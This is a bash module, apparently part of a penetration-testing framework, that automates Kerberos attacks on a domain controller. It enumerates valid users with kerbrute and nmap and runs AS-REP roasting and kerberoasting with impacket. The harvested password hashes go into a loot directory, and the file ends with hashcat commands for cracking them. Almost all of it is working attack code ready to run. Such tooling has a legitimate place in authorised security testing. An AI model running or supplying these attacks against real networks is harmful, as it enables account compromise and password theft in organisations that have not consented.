# shellcheck shell=bash
# kerberos.sh — 88/TCP+UDP
#   L1 nmap kerberos version
#   L2 kerbrute userenum — tries userlist (default: xato/jsmith lists); confirms valid users
#   L3 AS-REP roast via impacket-GetNPUsers (anon enum against DONT_REQ_PREAUTH)
#   L4 (needs creds) GetUserSPNs kerberoast
#   L5 nxc smb --generate-tgt / --kerberos auth check
#   bonus: time skew check (clockskew matters for kerberos auth)
run() {
  local T="$WR_TARGET"
  local D="${WR_DOMAIN:-}"
  local DC="${WR_DC_IP:-$T}"

  # time skew — kerberos needs <5min
  if wr_have ntpdate; then
    wr_run "L1 clock skew check (ntpdate -q)" -- ntpdate -q "$T"
  fi
  if wr_have nmap; then
    wr_run "L1 nmap krb5 scripts" -- nmap -Pn -n -p 88 --script 'krb5-enum-users' --script-args krb5-enum-users.realm="$D" "$T"
  fi

  if [[ -z "$D" ]]; then
    wr_warn "no --domain set; skipping kerbrute/GetNPUsers.  Run again with -d <realm>"
    return 0
  fi

  # ---- kerbrute user enum ----
  if wr_have kerbrute; then
    local ul="${WR_USERLIST:-}"
    [[ -z "$ul" || ! -f "$ul" ]] && ul="/usr/share/wordlists/seclists/Usernames/xato-net-10-million-usernames.txt"
    [[ ! -f "$ul" ]] && ul="/usr/share/seclists/Usernames/xato-net-10-million-usernames.txt"
    if [[ -f "$ul" ]]; then
      wr_run "L2 kerbrute userenum (10m usernames)" -- \
        kerbrute userenum -d "$D" --dc "$DC" "$ul" -o "$WR_LOOT/kerbrute_valid.txt"
    else
      wr_warn "no userlist on disk; install seclists:  apt install seclists"
    fi
  else
    wr_warn "install kerbrute:  https://github.com/ropnop/kerbrute"
  fi

  # ---- AS-REP roast with just a userlist (anon-safe) ----
  if wr_have impacket-GetNPUsers; then
    local users="$WR_LOOT/kerbrute_valid.txt"
    [[ -s "$users" ]] || users="$WR_LOOT/users.txt"
    if [[ -s "$users" ]]; then
      wr_run "L3 GetNPUsers (userlist, no creds — AS-REP roast)" -- \
        impacket-GetNPUsers "$D/" -usersfile "$users" -no-pass -dc-ip "$DC" -format hashcat \
        -outputfile "$WR_LOOT/asrep.hashes"
    fi
    # with creds — pull ALL asrep-able
    if [[ -n "$WR_USER" ]]; then
      if [[ -n "$WR_HASH" ]]; then
        wr_run "L3 GetNPUsers (authed, hash) — enumerate+roast" -- \
          impacket-GetNPUsers "$D/$WR_USER" -hashes "$WR_HASH" -dc-ip "$DC" -request -format hashcat \
          -outputfile "$WR_LOOT/asrep.hashes.authed"
      else
        wr_run "L3 GetNPUsers (authed, pass) — enumerate+roast" -- \
          impacket-GetNPUsers "$D/$WR_USER:$WR_PASS" -dc-ip "$DC" -request -format hashcat \
          -outputfile "$WR_LOOT/asrep.hashes.authed"
      fi
    fi
  fi

  # ---- kerberoast with creds ----
  if [[ -n "$WR_USER" ]] && wr_have impacket-GetUserSPNs; then
    if [[ -n "$WR_HASH" ]]; then
      wr_run "L4 GetUserSPNs (hash)" -- \
        impacket-GetUserSPNs "$D/$WR_USER" -hashes "$WR_HASH" -dc-ip "$DC" -request -outputfile "$WR_LOOT/kerb.hashes"
    else
      wr_run "L4 GetUserSPNs (pass)" -- \
        impacket-GetUserSPNs "$D/$WR_USER:$WR_PASS" -dc-ip "$DC" -request -outputfile "$WR_LOOT/kerb.hashes"
    fi
  fi

  wr_report "kerberos" "- asrep.hashes / kerb.hashes if any; crack with: hashcat -m 18200 asrep.hashes <wordlist>  /  hashcat -m 13100 kerb.hashes <wordlist>"
}
